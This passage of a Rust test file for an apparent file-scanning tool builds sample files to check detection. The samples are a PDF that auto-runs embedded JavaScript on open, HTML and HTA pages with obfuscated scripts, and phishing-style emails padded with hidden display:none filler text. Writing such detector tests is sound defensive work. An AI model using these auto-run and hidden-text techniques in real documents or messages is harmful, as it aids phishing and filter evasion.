    // The same script in a PDF and in a page
    let mut objects = vec![(
        1,
        "<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>".to_string(),
    )];
    objects.extend(
        PAGES
            .iter()
            .map(|(number, body)| (*number, body.to_string())),
    );
    objects.push((
        4,
        "<< /Type /Action /S /JavaScript /JS 5 0 R >>".to_string(),
    ));
    objects.push((
        5,
        format!(
            "<< /Length {} >>\nstream\n{hidden}\nendstream",
            hidden.len()
        ),
    ));
    let objects: Vec<(u32, &str)> = objects
        .iter()
        .map(|(number, body)| (*number, body.as_str()))
        .collect();
    let report = report_of(&folder, "b.pdf", &pdf(&objects));
    assert!(evidence(&report, "js_made_names")[0].starts_with("JavaScript in object 4: 54 names"));
    assert_eq!(evidence(&report, "js_text_from_table").len(), 1);

    let page = format!("<html><body><p>Invoice</p><script>var shown = 1;</script><script>{hidden}</script></body></html>");
    let report = report_of(&folder, "c.html", page.as_bytes());
    assert!(evidence(&report, "js_made_names")[0].starts_with("the page, script 2: 54 names"));
    // In a page the techniques are reported and do not add to the score: ordinary pages
    // hide their scripts as well. An HTML application is run like a script file
    assert_eq!(report["triage"]["severity"], "informational");
    let application = page.replace("<body>", "<head><hta:application id=\"a\"/></head><body>");
    let report = report_of(&folder, "f.hta", application.as_bytes());
    assert_eq!(evidence(&report, "js_made_names").len(), 1);
    assert_ne!(report["triage"]["severity"], "informational");

    // A script as a person writes it, and a script in another language
    let plain = "// Shows the total of an order\r\nfunction showTotal(order, customer) {\r\n  var total = order.price * order.count;\r\n  if (customer.isMember === true) { total = total - customer.discount; }\r\n  document.getElementById(\"total\").innerHTML = \"Total: \" + total;\r\n  return total;\r\n}\r\n".repeat(40);
    let report = report_of(&folder, "d.js", plain.as_bytes());
    assert_eq!(indicators(&report), Vec::<String>::new());
    assert_eq!(report["triage"]["severity"], "informational");
    let other: String = (0..12)
        .map(|n| format!("Set s{n} = CreateObject(\"Scrip\" + \"ting.D\" + \"ict\")\r\n"))
        .collect();
    let report = report_of(&folder, "e.vbs", other.as_bytes());
    assert_eq!(indicators(&report), Vec::<String>::new());
}

#[test]
fn text_that_a_message_holds_and_does_not_show_is_reported() {
    let folder = folder("hidden_text");
    let message = |body: &str| {
        format!(
            "From: Support <support@example.test>\r\nTo: a@example.test\r\nSubject: Your parcel\r\nMIME-Version: 1.0\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<html><body>{body}<p>Dear customer, your parcel is on its way.</p></body></html>\r\n"
        )
    };
    // Letters without sense before the letter, as bulk senders put them
    let noise: String = "fnNR319tF7iAt6TuKr9pZK8dCQKcLTkKgoBx1ssjBQ"
        .chars()
        .cycle()
        .take(4_000)
        .collect();
    let report = report_of(
        &folder,
        "a.eml",
        message(&format!("<div style=\"display:none\">{noise}</div>")).as_bytes(),
    );
    assert_eq!(indicators(&report), ["hidden_filler_text"]);
    assert!(evidence(&report, "hidden_filler_text")[0].starts_with(
        "the text of the message: 4000 characters, hidden with display:none, and 34 characters are shown"
    ));
    assert_eq!(report["triage"]["severity"], "medium");

    // The line for the list of messages, as ordinary messages have it
    let report = report_of(
        &folder,
        "b.eml",
        message(&format!(
            "<div style=\"display:none;max-height:0;overflow:hidden\">Track your parcel in the app.{}</div>",
            "&zwnj;&nbsp;".repeat(200)
        ))
        .as_bytes(),
    );
    assert_eq!(indicators(&report), Vec::<String>::new());
    assert_eq!(report["triage"]["severity"], "informational");

    // A page that is not a message hides menus and the like, and is not read for this
    let page =
        format!("<html><body><div style=\"display:none\">{noise}</div><p>Menu</p></body></html>");
    let report = report_of(&folder, "c.html", page.as_bytes());
    assert_eq!(indicators(&report), Vec::<String>::new());
}
